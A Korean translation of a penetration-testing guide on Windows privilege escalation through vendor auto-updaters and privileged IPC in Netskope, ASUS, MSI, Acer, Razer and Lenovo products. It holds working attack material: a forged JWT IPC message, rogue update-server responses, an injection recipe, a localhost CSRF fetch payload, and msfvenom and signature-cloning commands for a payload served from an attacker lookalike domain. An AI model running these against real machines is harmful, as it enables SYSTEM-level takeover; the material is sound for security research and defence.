# <span class="translation-source-anchor" id="abusing-enterprise-auto-updaters-and-privileged-ipc-eg-netskope-asus--msi"></span>엔터프라이즈 자동 업데이트 프로그램과 권한 있는 IPC 악용(예: Netskope, ASUS 및 MSI)

{{#include ../../banners/hacktricks-training.md}}

이 페이지에서는 엔터프라이즈 엔드포인트 에이전트와 업데이트 프로그램에서 발견되는 Windows 로컬 권한 상승 공격 체인의 한 유형을 일반화합니다. 이 유형은 접근하기 쉬운 IPC 인터페이스와 권한이 높은 업데이트 흐름을 노립니다. 대표적인 예로는 R129 미만의 Windows용 Netskope Client(CVE-2025-0309)가 있습니다. 이 경우 권한이 낮은 사용자가 등록 요청을 공격자가 제어하는 서버로 보내도록 유도한 다음, SYSTEM 서비스가 설치하는 악성 MSI를 전달할 수 있습니다.<sup>[[1]](#references)[[2]](#references)[[5]](#references)</sup>

유사한 제품을 대상으로 재사용할 수 있는 핵심 아이디어:
- 권한 있는 서비스의 로컬호스트 IPC를 악용해 재등록이나 재구성을 강제로 수행하고, 공격자 서버를 지정합니다.
- 공급업체의 업데이트 엔드포인트를 구현하고, 악성 신뢰할 수 있는 루트 CA를 전달한 다음, 업데이트 프로그램이 악성 "서명된" 패키지를 가리키도록 합니다.
- 허술한 서명자 검사(CN 허용 목록), 선택적 다이제스트 플래그, 느슨한 MSI 속성 검사를 우회합니다.
- IPC가 "암호화"되어 있다면 레지스트리에 저장된, 누구나 읽을 수 있는 시스템 식별자로부터 키/IV를 파생합니다.
- 서비스가 이미지 경로나 프로세스 이름으로 호출자를 제한한다면, 허용 목록에 있는 프로세스에 인젝션하거나 해당 프로세스를 일시 중단된 상태로 생성한 뒤 최소한의 스레드 컨텍스트 패치로 DLL을 부트스트랩합니다.

사용자 지정 로컬 TCP 서비스는 PIN이나 기타 애플리케이션 자격 증명을 요구하더라도 동일한 방식으로 ID와 입력 경계를 검토해야 합니다. 리스너가 속한 프로세스와 유효 서비스 계정을 파악한 다음, 실제 배포된 바이너리/버전을 확인하고 호출자가 제어하는 필드가 고정 버퍼에 복사되거나 자식 프로세스 명령을 구성하는 데 사용되기 전에 길이 검사를 거치는지 살펴봅니다. [Microsoft의 버퍼 오버런 방지 지침](https://learn.microsoft.com/en-us/windows/win32/secbp/avoiding-buffer-overruns)에서는 권한이 높은 네이티브 코드에서 검사되지 않은 외부 입력이 위험한 이유를 설명합니다. 루프백 리스너, 하드코딩된 자격 증명 또는 프로세스 이름만으로는 메모리 손상이나 SYSTEM 권한 실행이 입증되지 않습니다. 도달 가능성, 권한 부여, 코드 경로, 완화책은 각각 별도로 확인해야 합니다. 일상적인 열거는 수동적으로 수행하고, 실제 서비스에 충돌을 유발할 정도로 긴 입력을 보내지 마세요.

---
## <span class="translation-source-anchor" id="1-forcing-enrollment-to-an-attacker-server-via-localhost-ipc"></span>1) 로컬호스트 IPC를 통해 등록 요청을 공격자 서버로 유도하기

많은 에이전트에는 JSON을 사용해 로컬호스트 TCP를 통해 SYSTEM 서비스와 통신하는 사용자 모드 UI 프로세스가 포함되어 있습니다.

Netskope에서 관찰된 구성:
- UI: stAgentUI(낮은 무결성 수준) ↔ 서비스: stAgentSvc(SYSTEM)
- IPC 명령 ID 148: IDP_USER_PROVISIONING_WITH_TOKEN

공격 흐름:
1) 클레임이 백엔드 호스트(예: AddonUrl)를 제어하는 JWT 등록 토큰을 만듭니다. 서명이 필요하지 않도록 alg=None을 사용합니다.
2) JWT와 테넌트 이름을 포함해 프로비저닝 명령을 호출하는 IPC 메시지를 전송합니다:

```json
{
  "148": {
    "idpTokenValue": "<JWT with AddonUrl=attacker-host; header alg=None>",
    "tenantName": "TestOrg"
  }
}
```

3) 서비스가 등록/구성을 위해 악성 서버에 접속하기 시작합니다. 예를 들면:
- /v1/externalhost?service=enrollment
- /config/user/getbrandingbyemail

Notes:
- 호출자 검증이 경로/이름 기반이라면 허용 목록에 등록된 공급업체 바이너리에서 요청을 시작하세요(§4 참조).<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="network-exposed-management-ipc"></span>네트워크에 노출된 관리 IPC

이 신뢰 경계가 항상 로컬 호스트로 제한되는 것은 아닙니다. 보고된 MyReport Updater 2.1.1 사례에서는 `LocalSystem` 서비스가 모든 인터페이스에서 수신 대기하고, 참조 호스트와 포트 및 운영 모드를 변경하는 인증되지 않은 gRPC 요청을 받아들였습니다. 원격 공격이 가능하려면 리스너에 대한 네트워크 접근과 서비스에서 선택한 참조 대상으로 나가는 연결이 모두 필요했습니다. 이 조건들은 이후 패키지 흐름이 파일 쓰기 경계를 넘을 수 있는지 여부와 별도로 평가하세요.<sup>[[16]](#references)</sup>

---
## <span class="translation-source-anchor" id="2-hijacking-the-update-channel-to-run-code-as-system"></span>2) 업데이트 채널을 하이재킹해 SYSTEM 권한으로 코드 실행

클라이언트가 사용자의 서버와 통신하면, 예상되는 엔드포인트를 구현하고 공격자 MSI로 유도하세요. 일반적인 순서는 다음과 같습니다.

1) /v2/config/org/clientconfig → 업데이트 간격을 매우 짧게 설정한 JSON 구성을 반환합니다. 예:
```json
{
  "clientUpdate": { "updateIntervalInMin": 1 },
  "check_msi_digest": false
}
```
2) /config/ca/cert → PEM CA 인증서를 반환합니다. 서비스는 이 인증서를 로컬 컴퓨터의 신뢰할 수 있는 루트 저장소에 설치합니다.
3) /v2/checkupdate → 악성 MSI와 가짜 버전을 가리키는 메타데이터를 제공합니다.

실제 환경에서 흔히 확인되는 검사를 우회하는 방법:
- 서명자 CN 허용 목록: 서비스는 Subject CN이 “netSkope Inc” 또는 “Netskope, Inc.”와 일치하는지만 확인할 수 있습니다. 공격자의 CA로 해당 CN을 가진 리프 인증서를 발급하고 MSI에 서명할 수 있습니다.
- CERT_DIGEST 속성: CERT_DIGEST라는 이름의 무해한 MSI 속성을 포함합니다. 설치 시에는 검증하지 않습니다.
- 선택적 다이제스트 검증: 구성 플래그(예: check_msi_digest=false)를 사용해 추가 암호화 검증을 비활성화합니다.

결과: SYSTEM 서비스가 다음 위치에서 MSI를 설치해
C:\ProgramData\Netskope\stAgent\data\*.msi
임의의 코드를 NT AUTHORITY\SYSTEM로 실행합니다.<sup>[[1]](#references)[[2]](#references)</sup>

패치 우회에서 얻을 교훈: 공급업체가 업데이트 출처를 암호학적으로 인증하는 대신 소수의 “신뢰할 수 있는” 도메인을 허용 목록에 추가하는 방식으로 대응한다면, 트래픽을 계속 유도할 수 있는 공급업체 소유 리디렉터나 리버스 프록시를 찾아보세요. Netskope의 경우, 공개된 후속 연구에 따르면 R129 시대의 허용 목록은 공격자가 제어하는 Azure App Service 콘텐츠를 프록시하는 `rproxy.goskope.com`을 통해 여전히 악용될 수 있었습니다. 호스트 이름 허용 목록은 신뢰 경계가 아니라 장애물 정도로 여기세요.<sup>[[14]](#references)</sup>

또 다른 실패 유형은 **일관성은 있지만 인증되지 않은 패키지 메타데이터**입니다. MyReport 사례에서는 공격자가 제어하는 참조 서버가 수정된 아카이브를 제공했고, 중간자가 업데이터에 도달하기 전에 공급업체의 MD5 다이제스트와 크기 응답을 변경했습니다. 이 값들이 일치하는지 확인한 것은 응답 간 일관성뿐이었으며, 공급업체 출처를 확인한 것은 아니었습니다. MD5 충돌은 필요하지 않았습니다. 호출자가 설치 디렉터리를 선택할 수 있었기 때문에 권한이 있는 추출 작업은 파일 쓰기 경계가 되었습니다. 그 결과로 발생하는 DLL 로딩 원시 기능은 [임의 파일 쓰기를 DLL 하이재킹으로 연결하기](dll-hijacking/#chaining-an-arbitrary-file-write-into-a-missing-dll-hijack)에서 다룹니다.<sup>[[16]](#references)</sup>

---
## <span class="translation-source-anchor" id="3-forging-encrypted-ipc-requests-when-present"></span>3) 암호화된 IPC 요청 위조(있는 경우)

R127부터 Netskope는 IPC JSON을 Base64처럼 보이는 encryptData 필드로 감쌌습니다. 리버스 엔지니어링 결과, 모든 사용자가 읽을 수 있는 레지스트리 값에서 키/IV를 파생하는 AES 방식임이 드러났습니다:
- 키 = HKLM\SOFTWARE\NetSkope\Provisioning\nsdeviceidnew
- IV  = HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProductID

공격자는 암호화를 재현하고 일반 사용자 권한으로 유효한 암호화 명령을 보낼 수 있습니다.<sup>[[1]](#references)[[2]](#references)</sup> 일반적인 팁: 에이전트가 갑자기 IPC를 “암호화”하기 시작한다면, HKLM 아래의 장치 ID, 제품 GUID, 설치 ID가 암호화 재료로 사용되는지 확인하세요.

---
## <span class="translation-source-anchor" id="4-bypassing-ipc-caller-allow-lists-pathname-checks"></span>4) IPC 호출자 허용 목록 우회(경로/이름 확인)

일부 서비스는 TCP 연결의 PID를 확인하고 실행 파일 경로/이름을 Program Files 아래에 있는 허용 목록의 공급업체 바이너리(예: stagentui.exe, bwansvc.exe, epdlp.exe)와 비교하여 피어를 인증하려 합니다.

실용적인 우회 방법 두 가지:
- 허용 목록에 있는 프로세스(예: nsdiag.exe)에 DLL을 삽입하고 그 내부에서 IPC 프록시를 실행합니다.
- 허용 목록에 있는 바이너리를 일시 중단 상태로 실행하고 CreateRemoteThread를 사용하지 않고 프록시 DLL을 부트스트랩하여(§5 참조) 드라이버가 적용하는 변조 방지 규칙을 충족합니다.<sup>[[1]](#references)[[2]](#references)</sup>

---
## <span class="translation-source-anchor" id="5-tamper-protection-friendly-injection-suspended-process--ntcontinue-patch"></span>5) 변조 방지에 친화적인 삽입: 일시 중단된 프로세스 + NtContinue 패치

제품에는 보호된 프로세스의 핸들에서 위험한 권한을 제거하는 미니필터/OB 콜백 드라이버(예: Stadrv)가 포함되는 경우가 많습니다:
- 프로세스: PROCESS_TERMINATE, PROCESS_CREATE_THREAD, PROCESS_VM_READ, PROCESS_DUP_HANDLE, PROCESS_SUSPEND_RESUME 제거
- 스레드: THREAD_GET_CONTEXT, THREAD_QUERY_LIMITED_INFORMATION, THREAD_RESUME, SYNCHRONIZE만 허용

이러한 제약을 준수하는 신뢰할 수 있는 사용자 모드 로더:
1) 공급업체 바이너리를 CREATE_SUSPENDED 플래그와 함께 CreateProcess로 실행합니다.
2) 허용된 핸들을 얻습니다. 프로세스에는 PROCESS_VM_WRITE | PROCESS_VM_OPERATION을, 스레드에는 THREAD_GET_CONTEXT/THREAD_SET_CONTEXT가 포함된 핸들(또는 알려진 RIP 위치의 코드를 패치하는 경우 THREAD_RESUME만 포함된 핸들)을 얻습니다.
3) ntdll!NtContinue(또는 초기에 실행되며 매핑이 보장된 다른 썽크)를 DLL 경로에 대해 LoadLibraryW를 호출한 다음 원래 위치로 돌아가는 짧은 스텁으로 덮어씁니다.
4) ResumeThread를 호출해 프로세스 내부에서 스텁을 실행하고 DLL을 로드합니다.

이미 보호된 프로세스에서 PROCESS_CREATE_THREAD 또는 PROCESS_SUSPEND_RESUME을 사용한 적이 없으므로(직접 생성했기 때문에) 드라이버 정책을 준수합니다.<sup>[[1]](#references)[[2]](#references)</sup>

---
## <span class="translation-source-anchor" id="6-practical-tooling"></span>6) 실용적인 도구
- NachoVPN(Netskope 플러그인)은 불량 CA 생성, 악성 MSI 서명 작업을 자동화하고 필요한 엔드포인트인 /v2/config/org/clientconfig, /config/ca/cert, /v2/checkupdate를 제공합니다.<sup>[[3]](#references)</sup>
- UpSkope는 임의의 IPC 메시지(선택적으로 AES 암호화)를 구성하며, 허용 목록에 있는 바이너리에서 메시지를 전송하도록 일시 중단된 프로세스에 삽입하는 기능을 포함하는 맞춤형 IPC 클라이언트입니다.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="7-fast-triage-workflow-for-unknown-updateripc-surfaces"></span>7) 알 수 없는 업데이터/IPC 표면을 위한 신속한 초기 분석 워크플로

새 엔드포인트 에이전트나 메인보드 “도우미” 제품군을 접했을 때, 간단한 워크플로만으로도 유망한 권한 상승(privesc) 표적인지 대체로 판별할 수 있습니다:<sup>[[6]](#references)</sup>

1) 루프백 리스너를 열거하고 이를 공급업체 프로세스와 연결합니다:

```powershell
Get-NetTCPConnection -State Listen |
  Where-Object {$_.LocalAddress -in @('127.0.0.1', '::1', '0.0.0.0', '::')} |
  Select-Object LocalAddress,LocalPort,OwningProcess,
    @{n='Process';e={(Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).Path}}
```

2) 후보 명명된 파이프를 열거합니다:

```powershell
[System.IO.Directory]::GetFiles("\\.\pipe\") | Select-String -Pattern 'asus|msi|razer|acer|agent|update'
```

3) 플러그인 기반 IPC 서버가 사용하는 레지스트리 기반 라우팅 데이터를 수집합니다:

```powershell
Get-ChildItem 'HKLM:\SOFTWARE\WOW6432Node\MSI\MSI Center\Component' |
  Select-Object PSChildName
```

4) 먼저 사용자 모드 클라이언트에서 엔드포인트 이름, JSON 키, 명령 ID를 추출합니다. 패킹된 Electron/.NET 프런트엔드에서는 전체 스키마가 드러나는 경우가 많습니다:

```powershell
Select-String -Path 'C:\Program Files\Vendor\**\*.js','C:\Program Files\Vendor\**\*.dll' `
  -Pattern '127.0.0.1|localhost|UpdateApp|checkupdate|NamedPipe|LaunchProcess|Origin'
```

5) 결국 프로세스를 실행하는 코드 경로만 보지 말고, 실제 신뢰 판정 로직을 찾습니다:

```powershell
Select-String -Path 'C:\Program Files\Vendor\**\*.exe','C:\Program Files\Vendor\**\*.dll','C:\Program Files\Vendor\**\*.js' `
  -Pattern 'WinVerifyTrust|CryptQueryObject|Origin|Referer|Subject|CN=|ExecuteTask|LaunchProcess|CreateProcessAsUser'
```

우선 조사할 만한 패턴:
- `CryptQueryObject`/인증서 파싱은 하지만 `WinVerifyTrust`를 사용하지 않는다면, 대개 “인증서가 존재한다”는 사실을 “인증서가 신뢰할 수 있다”는 뜻으로 취급한 것입니다. 이로 인해 인증서 복제나 기타 가짜 서명자 기법이 가능해집니다.
- `Origin`, `Referer`, 다운로드 URL, 프로세스 이름 또는 서명자 CN에 대한 부분 문자열/접미사 검사는 인증이 아닙니다. `contains(".vendor.com")`은 공격자가 제어하는 유사 도메인으로 악용할 수 있는 경우가 많습니다.
- 권한이 낮은 GUI가 “파일을 신뢰할 수 있다”고 판정하고 SYSTEM 브로커가 그 결과를 그대로 사용한다면, 클라이언트 측 DLL/JS를 패치하거나 다시 구현하는 것만으로도 경계를 완전히 우회하는 경우가 많습니다(Razer 방식의 검증 분리).
- 브로커가 페이로드를 `%TEMP%`/`C:\Windows\Temp`에 복사한 뒤 그 경로에서 검증하거나 실행을 예약한다면, TOCTOU 교체가 가능한 시간 구간과 더 약한 검사를 수행하는 대체 `ExecuteTask()` 래퍼를 제공하는 인접 플러그인 모듈을 즉시 확인합니다.<sup>[[6]](#references)</sup>

명명된 파이프를 많이 사용하는 표적이라면, 프로토콜을 깊이 리버스 엔지니어링하기 전에 PipeViewer를 사용해 취약한 DACL과 원격에서 접근 가능한 파이프를 빠르게 찾아볼 수 있습니다.<sup>[[11]](#references)</sup>

표적이 PID, 이미지 경로 또는 프로세스 이름만으로 호출자를 인증한다면, 이를 보안 경계가 아닌 작은 장애물 정도로 간주합니다. 합법적인 클라이언트에 주입하거나 허용 목록에 있는 프로세스에서 연결하면 서버 검사를 통과하는 데 충분한 경우가 많습니다. 명명된 파이프에 관해서는 [클라이언트 가장 및 파이프 악용을 다루는 이 페이지](named-pipe-client-impersonation.md)에서 해당 기법을 더 자세히 설명합니다.

권한이 높은 **정리 또는 복원 브로커**의 경우, 파이프 ACL뿐 아니라 경로 신뢰 경계도 살펴봅니다. 서비스 실행 파일과 설치 디렉터리가 보호되어 있더라도, 권한이 낮은 호출자가 공유 디렉터리에서 복원 대상을 선택하거나 준비된 백업 아티팩트의 이름을 바꿀 수 있습니다. 호출자가 복원 명령에 접근할 수 있는지, 정확한 준비 입력 파일이나 파일 이름을 수정할 수 있는지, 브로커가 더 높은 권한으로 실행되는지, 복원 작업이 선택한 보호 경로에 실제로 기록하는지 각각 확인합니다. 쓰기 가능한 준비 디렉터리나 읽을 수 있는 파이프만으로 임의의 권한 상승 쓰기가 성립하는 것은 아닙니다. 대상 경로 매핑과 서비스 동작은 코드 검토나 통제된 테스트를 통해 확인해야 합니다. 수동 열거 중에는 알 수 없는 정리 명령을 실행하지 마세요. 사용자 파일을 삭제할 수 있습니다.

---
## <span class="translation-source-anchor" id="8-modular-add-in-brokers-authenticated-only-by-vendor-signatures-lenovo-vantage-pattern"></span>8) 공급업체 서명만으로 인증하는 모듈식 추가 기능 브로커(Lenovo Vantage 패턴)

새롭게 조사할 만한 변형은 **서명된 클라이언트 RPC 브로커**입니다. 권한이 낮은 Lenovo 서명 데스크톱 프로세스가 SYSTEM 서비스와 통신하고, 서비스는 JSON 명령을 `%ProgramData%` 아래의 XML 기술 추가 기능 집합으로 전달합니다. **허용되는 서명 클라이언트 중 하나의 내부에서** 코드 실행에 성공하면, 모든 `runas="system"` 계약이 공격 표면에 포함됩니다.<sup>[[15]](#references)</sup>

Lenovo Vantage 연구에서 관찰된 가치 높은 기법:
- **호출자가 공급업체 서명을 받았다는 이유만으로 신뢰하기**: 연구자들은 쓰기 가능한 디렉터리에 Lenovo 서명 EXE를 복사하고 DLL 사이드로딩(`profapi.dll`) 조건을 충족해, 서비스가 이미 신뢰하는 클라이언트 내부에서 임의 코드를 실행함으로써 인증된 컨텍스트에 도달했습니다.
- **매니페스트 기반 공격 표면 탐색**: 추가 기능은 `C:\ProgramData\Lenovo\Vantage\Addins\*.xml` 아래에 선언되어 있습니다. 일부 계약은 `SYSTEM` 권한으로 실행되므로, 이러한 매니페스트를 열거하면 브로커 자체를 리버스 엔지니어링하는 것보다 실제 권한 상승 명령을 더 빠르게 찾아낼 수 있습니다.
- **인증된 채널 뒤에 숨은 명령별 취약점**: 신뢰된 클라이언트 내부에 진입한 뒤, 공개된 조사에서는 업데이트/설치 명령의 경로 순회 및 경쟁 조건, 권한이 높은 설정 데이터베이스의 원시 SQL 악용, 의도된 하이브 외부에 쓰기를 허용하는 부분 문자열 기반 레지스트리 경로 검사 문제가 발견되었습니다.

대상 시스템에서 유용한 정찰 방법:

```powershell
Get-ChildItem "$env:ProgramData\Lenovo\Vantage\Addins" -Filter *.xml |
  Select-String -Pattern 'runas="system"|<name>|<namespace>'
```

```powershell
Select-String -Path 'C:\Program Files\Lenovo\**\*.dll','C:\Program Files\Lenovo\**\*.exe' `
  -Pattern 'contract|command|payload|DeleteTable|DeleteSetting|Set-KeyChildren|DownloadAndInstallAppComponent|InstallOnly'
```

실무적인 요점: 보조 도구 모음이 먼저 **호출자 프로세스**를 인증한 다음 수십 개의 플러그인/추가 기능 명령으로 전달하는 브로커를 노출하는 경우, 정문 신뢰 검사를 우회한 것으로 끝내지 마세요. 매니페스트/계약 테이블을 덤프하고 권한이 높은 각 명령을 개별적으로 퍼징하세요. 인증된 채널 뒤에는 대개 2차 취약점이 몇 가지 숨어 있습니다.

---
## <span class="translation-source-anchor" id="1-browser-to-localhost-csrf-against-privileged-http-apis-asus-driverhub"></span>1) 권한이 높은 HTTP API를 대상으로 한 브라우저-로컬호스트 CSRF(ASUS DriverHub)

DriverHub는 127.0.0.1:53000에서 브라우저 호출을 기대하는 사용자 모드 HTTP 서비스(ADU.exe)를 제공합니다. https://driverhub.asus.com. Origin 헤더와 `/asus/v1.0/*`에서 노출되는 다운로드 URL에 대해 `string_contains(".asus.com")`을 수행하는 것이 Origin 필터의 전부입니다. 따라서 `https://driverhub.asus.com.attacker.tld` 같은 공격자 제어 호스트도 검사를 통과하며 JavaScript에서 상태를 변경하는 요청을 보낼 수 있습니다.<sup>[[6]](#references)</sup> 추가 우회 패턴은 [CSRF 기본 사항](../../pentesting-web/csrf-cross-site-request-forgery.md)을 참고하세요.

실제 공격 흐름:
1) `.asus.com`이 포함된 도메인을 등록하고 그곳에 악성 웹페이지를 호스팅합니다.
2) `fetch` 또는 XHR을 사용해 `http://127.0.0.1:53000`의 권한이 높은 엔드포인트(예: `Reboot`, `UpdateApp`)를 호출합니다.
3) 핸들러가 기대하는 JSON 본문을 보냅니다. 압축된 프런트엔드 JS에 아래 스키마가 나와 있습니다.

```javascript
fetch("http://127.0.0.1:53000/asus/v1.0/Reboot", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ Event: [{ Cmd: "Reboot" }] })
});
```

아래에 나온 PowerShell CLI조차도 Origin 헤더를 신뢰된 값으로 위조하면 성공합니다:

```powershell
Invoke-WebRequest -Uri "http://127.0.0.1:53000/asus/v1.0/Reboot" -Method Post \
  -Headers @{Origin="https://driverhub.asus.com"; "Content-Type"="application/json"} \
  -Body (@{Event=@(@{Cmd="Reboot"})}|ConvertTo-Json)
```

따라서 공격자 사이트를 브라우저로 방문하기만 해도 클릭 한 번으로(또는 `onload`를 이용하면 클릭 없이) SYSTEM 권한 도우미를 작동시키는 로컬 CSRF가 발생합니다.

---
## <span class="translation-source-anchor" id="2-insecure-code-signing-verification--certificate-cloning-asus-updateapp"></span>2) 안전하지 않은 코드 서명 검증 및 인증서 복제(ASUS UpdateApp)

`/asus/v1.0/UpdateApp`은 JSON 본문에 지정된 임의의 실행 파일을 다운로드해 `C:\ProgramData\ASUS\AsusDriverHub\SupportTemp`에 캐시합니다. 다운로드 URL 검증에도 동일한 부분 문자열 로직이 재사용되므로 `http://updates.asus.com.attacker.tld:8000/payload.exe`가 허용됩니다. 다운로드가 끝나면 ADU.exe는 PE에 서명이 포함되어 있는지, Subject 문자열이 ASUS와 일치하는지만 확인한 후 실행합니다. `WinVerifyTrust` 검사도, 인증서 체인 검증도 없습니다.

공격에 활용하는 방법:
1) 페이로드를 만듭니다(예: `msfvenom -p windows/exec CMD=notepad.exe -f exe -o payload.exe`).
2) ASUS의 서명자를 복제해 페이로드에 적용합니다(예: `python sigthief.py -i ASUS-DriverHub-Installer.exe -t payload.exe -o pwn.exe`).
3) `.asus.com`과 유사한 도메인에 `pwn.exe`를 호스팅한 뒤, 위에서 설명한 브라우저 CSRF로 UpdateApp을 실행합니다.

Origin 및 URL 필터는 모두 부분 문자열을 기준으로 하고 서명자 검사는 문자열만 비교하므로, DriverHub는 공격자의 바이너리를 가져와 상승된 권한으로 실행합니다.<sup>[[6]](#references)</sup>

---
## <span class="translation-source-anchor" id="1-toctou-inside-updater-copyexecute-paths-msi-center-cmd_autoupdatesdk"></span>1) 업데이터의 복사/실행 경로 내부 TOCTOU(MSI Center CMD_AutoUpdateSDK)

MSI Center의 SYSTEM 서비스는 각 프레임이 `4-byte ComponentID || 8-byte CommandID || ASCII arguments`인 TCP 프로토콜을 노출합니다. 코어 구성 요소(Component ID `0f 27 00 00`)에는 `CMD_AutoUpdateSDK = {05 03 01 08 FF FF FF FC}`가 포함되어 있습니다. 해당 핸들러는 다음과 같이 동작합니다.
1) 제공된 실행 파일을 `C:\Windows\Temp\MSI Center SDK.exe`에 복사합니다.
2) `CS_CommonAPI.EX_CA::Verify`를 통해 서명을 확인합니다(인증서 주체가 “MICRO-STAR INTERNATIONAL CO., LTD.”와 일치하고 `WinVerifyTrust`가 성공해야 함).
3) 임시 파일을 공격자가 제어하는 인수와 함께 SYSTEM 권한으로 실행하는 예약 작업을 만듭니다.

복사된 파일은 확인과 `ExecuteTask()` 사이에 잠기지 않습니다. 공격자는 다음과 같이 할 수 있습니다.
- 정상적인 MSI 서명 바이너리를 가리키는 Frame A를 전송합니다(서명 검사를 통과하고 작업이 대기열에 등록되도록 함).
- 검증이 완료된 직후 `MSI Center SDK.exe`를 덮어쓰도록 악성 페이로드를 가리키는 Frame B 메시지를 반복 전송해 경합을 유도합니다.

스케줄러가 작업을 실행할 때는 원본 파일을 검증했음에도 덮어쓴 페이로드를 SYSTEM 권한으로 실행합니다. 안정적으로 악용하려면 두 개의 고루틴/스레드로 CMD_AutoUpdateSDK를 반복 호출해 TOCTOU 구간에서 경합을 이겨야 합니다.<sup>[[6]](#references)</sup>

---
## <span class="translation-source-anchor" id="2-abusing-custom-system-level-ipc--impersonation-msi-center--acer-control-centre"></span>2) 사용자 지정 SYSTEM 수준 IPC 및 가장 악용(MSI Center + Acer Control Centre)

### <span class="translation-source-anchor" id="msi-center-tcp-command-sets"></span>MSI Center TCP 명령 집합
- `MSI.CentralServer.exe`가 로드하는 각 플러그인/DLL에는 `HKLM\SOFTWARE\MSI\MSI_CentralServer`에 저장된 Component ID가 할당됩니다. 프레임의 첫 4바이트로 해당 구성 요소를 선택하므로 공격자는 임의 모듈로 명령을 라우팅할 수 있습니다.
- 플러그인은 자체 작업 실행기를 정의할 수 있습니다. `Support\API_Support.dll`은 `CMD_Common_RunAMDVbFlashSetup = {05 03 01 08 01 00 03 03}`을 노출하고 **서명 검증 없이** `API_Support.EX_Task::ExecuteTask()`를 직접 호출합니다. — 모든 로컬 사용자가 `C:\Users\<user>\Desktop\payload.exe`을 지정하면 SYSTEM 권한으로 확실하게 실행할 수 있습니다.
- Wireshark로 루프백 트래픽을 도청하거나 dnSpy에서 .NET 바이너리를 계측하면 Component ↔ command 매핑을 빠르게 알아낼 수 있습니다. 그런 다음 사용자 지정 Go/Python 클라이언트로 프레임을 재전송할 수 있습니다.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="acer-control-centre-named-pipes--impersonation-levels"></span>Acer Control Centre 명명된 파이프 및 가장 수준
- `ACCSvc.exe`(SYSTEM)는 `\\.\pipe\treadstone_service_LightMode`를 노출하며, 임의 접근 제어 목록(ACL)으로 원격 클라이언트(예: `\\TARGET\pipe\treadstone_service_LightMode`)의 접근을 허용합니다. 파일 경로와 함께 명령 ID `7`을 전송하면 서비스의 프로세스 생성 루틴이 호출됩니다.
- 클라이언트 라이브러리는 인수와 함께 매직 종료 바이트(113)를 직렬화합니다. Frida/`TsDotNetLib`를 사용한 동적 계측([리버싱 도구 및 기본 방법](../../reversing/reversing-tools-basic-methods/README.md)에서 계측 팁 참조)을 통해 네이티브 핸들러가 이 값을 다음과 같이 변환한다는 것을 확인할 수 있습니다. 그런 다음 `SECURITY_IMPERSONATION_LEVEL`과 무결성 SID를 지정하고 `CreateProcessAsUser`를 호출합니다.
- 113(`0x71`)을 114(`0x72`)로 바꾸면 전체 SYSTEM 토큰을 유지하고 높은 무결성 SID(`S-1-16-12288`)를 설정하는 일반 분기로 들어갑니다. 따라서 생성된 바이너리는 로컬과 원격 시스템 모두에서 제한 없이 SYSTEM 권한으로 실행됩니다.
- 노출된 설치 프로그램 플래그(`Setup.exe -nocheck`)와 함께 사용하면 실험실 VM에서도 ACC를 설치하고 제조업체 하드웨어 없이 파이프를 시험할 수 있습니다.<sup>[[6]](#references)</sup>

이러한 IPC 취약점은 localhost 서비스가 상호 인증(ALPC SID, `ImpersonationLevel=Impersonation` 필터, 토큰 필터링)을 적용해야 하는 이유와, 임의 바이너리 실행을 지원하는 모든 모듈의 도우미가 동일한 서명 검증을 적용해야 하는 이유를 보여 줍니다.

---
## <span class="translation-source-anchor" id="3-comipc-elevator-helpers-backed-by-weak-user-mode-validation-razer-synapse-4"></span>3) 취약한 사용자 모드 검증을 기반으로 하는 COM/IPC “엘리베이터” 도우미(Razer Synapse 4)

Razer Synapse 4는 이 계열에 또 하나의 유용한 패턴을 추가했습니다. 권한이 낮은 사용자가 COM 도우미에 `RzUtility.Elevator`를 통해 프로세스를 시작하도록 요청할 수 있으며, 신뢰 여부 결정은 권한이 높은 경계 내부에서 견고하게 적용되는 대신 사용자 모드 DLL(`simple_service.dll`)에 위임됩니다.

관찰된 악용 경로:
- COM 개체 `RzUtility.Elevator`를 인스턴스화합니다.
- 권한 상승 실행을 요청하려면 `LaunchProcessNoWait(<path>, "", 1)`를 호출합니다.
- 공개 PoC에서는 요청을 보내기 전에 `simple_service.dll` 내 PE 서명 검사를 우회하도록 패치하여 공격자가 선택한 임의의 실행 파일을 시작할 수 있게 합니다.<sup>[[6]](#references)[[10]](#references)</sup>

최소 PowerShell 호출:

```powershell
$com = New-Object -ComObject 'RzUtility.Elevator'
$com.LaunchProcessNoWait("C:\Users\Public\payload.exe", "", 1)
```

일반적인 교훈: “도우미” 제품군을 리버스 엔지니어링할 때 localhost TCP나 명명된 파이프만 확인하고 그치지 마세요. `Elevator`, `Launcher`, `Updater`, `Utility`와 같은 이름의 COM 클래스를 확인한 다음, 권한이 높은 서비스가 대상 바이너리 자체를 실제로 검증하는지, 아니면 패치할 수 있는 사용자 모드 클라이언트 DLL이 계산한 결과를 단순히 신뢰하는지 검증하세요. 이 패턴은 Razer 외에도 적용됩니다. 권한이 높은 브로커가 권한이 낮은 쪽에서 전달된 허용/거부 결정에 의존하는 분리형 설계라면 모두 권한 상승 공격 표면의 후보입니다.


---
## <span class="translation-source-anchor" id="predictable-temp-script-execution-during-msi-repair-checkmk-agent--cve-2024-0670"></span>MSI 복구 중 예측 가능한 임시 스크립트 실행(Checkmk Agent / CVE-2024-0670)

일부 Windows 에이전트는 여전히 임시 `.cmd` 파일을 `C:\Windows\Temp`에 기록하고 `SYSTEM` 권한으로 실행하는 방식으로 권한이 필요한 작업을 처리합니다. 파일 이름을 예측할 수 있고 서비스가 기존 파일을 안전하게 다시 만들지 않는다면, 권한이 낮은 사용자가 앞으로 생성될 임시 파일을 **읽기 전용**으로 미리 만들어 권한이 높은 프로세스가 자체 스크립트 대신 공격자가 제어하는 콘텐츠를 실행하게 할 수 있습니다.

취약한 Checkmk Agent 빌드에서 관찰됨:
- 임시 파일 패턴: `cmk_all_<PID>_1.cmd`
- 영향을 받는 브랜치: `2.0.0`, `2.1.0`, `2.2.0`
- 트리거: 캐시된 에이전트 패키지의 MSI **복구** <sup>[[8]](#references)[[9]](#references)</sup>

실무 워크플로:
1. 현재 프로세스 ID 또는 실행 중인 에이전트 PID를 바탕으로 현실적인 PID 범위를 추정합니다.
